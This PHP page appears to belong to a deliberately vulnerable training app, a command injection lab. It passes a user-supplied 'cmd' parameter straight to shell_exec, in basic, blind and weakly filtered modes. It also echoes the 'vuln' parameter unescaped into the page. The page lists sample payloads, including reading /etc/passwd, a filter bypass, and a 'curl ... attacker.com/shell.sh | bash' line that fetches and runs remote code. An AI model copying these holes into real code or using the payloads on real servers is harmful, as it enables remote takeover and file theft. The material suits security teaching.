<?php
// DVPS - Command Injection Lab
$vuln = $_GET['vuln'] ?? 'basic';
$cmd = $_GET['cmd'] ?? 'whoami';
$output = '';

if ($cmd) {
    switch($vuln) {
        case 'basic':
            // Direct command execution
            $output = shell_exec($cmd);
            break;
        case 'blind':
            // Blind command execution
            shell_exec($cmd);
            $output = "Command executed (check your listener)";
            break;
        case 'filtered':
            // With basic filter
            $filtered = str_replace([';', '&', '|'], '', $cmd);
            $output = shell_exec('ping -c 1 ' . $filtered);
            break;
    }
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Command Injection Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>💻 Command Injection Lab</h1>
        <a href="../index.php">← Back to Injection Labs</a>

        <div class="vuln-type">
            <h3>Vulnerability Type: <?= ucfirst($vuln) ?> Command Injection</h3>
            <p>Try these payloads:</p>
            <ul>
                <li><strong>Basic:</strong> whoami; ls -la</li>
                <li><strong>Chained:</strong> 127.0.0.1 & cat /etc/passwd</li>
                <li><strong>Blind:</strong> curl http://attacker.com/shell.sh | bash</li>
                <li><strong>Filter Bypass:</strong> 127.0.0.1 %26%26 cat /etc/passwd</li>
            </ul>
        </div>

        <div>
            <a href="?vuln=basic">Basic</a> |
            <a href="?vuln=blind">Blind</a> |
            <a href="?vuln=filtered">With Filter</a>
        </div>

        <form method="GET">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            Command: <input type="text" name="cmd" value="<?= htmlspecialchars($cmd) ?>" style="width: 400px;">
            <button type="submit">Execute</button>
        </form>

        <div class="user-input">
            <strong>Executed Command:</strong> <?= htmlspecialchars($cmd) ?>
        </div>

        <?php if ($output): ?>
            <div class="result">
                <strong>Output:</strong><br>
                <pre><?= htmlspecialchars($output) ?></pre>
            </div>
        <?php endif; ?>
    </div>
</body>
</html>
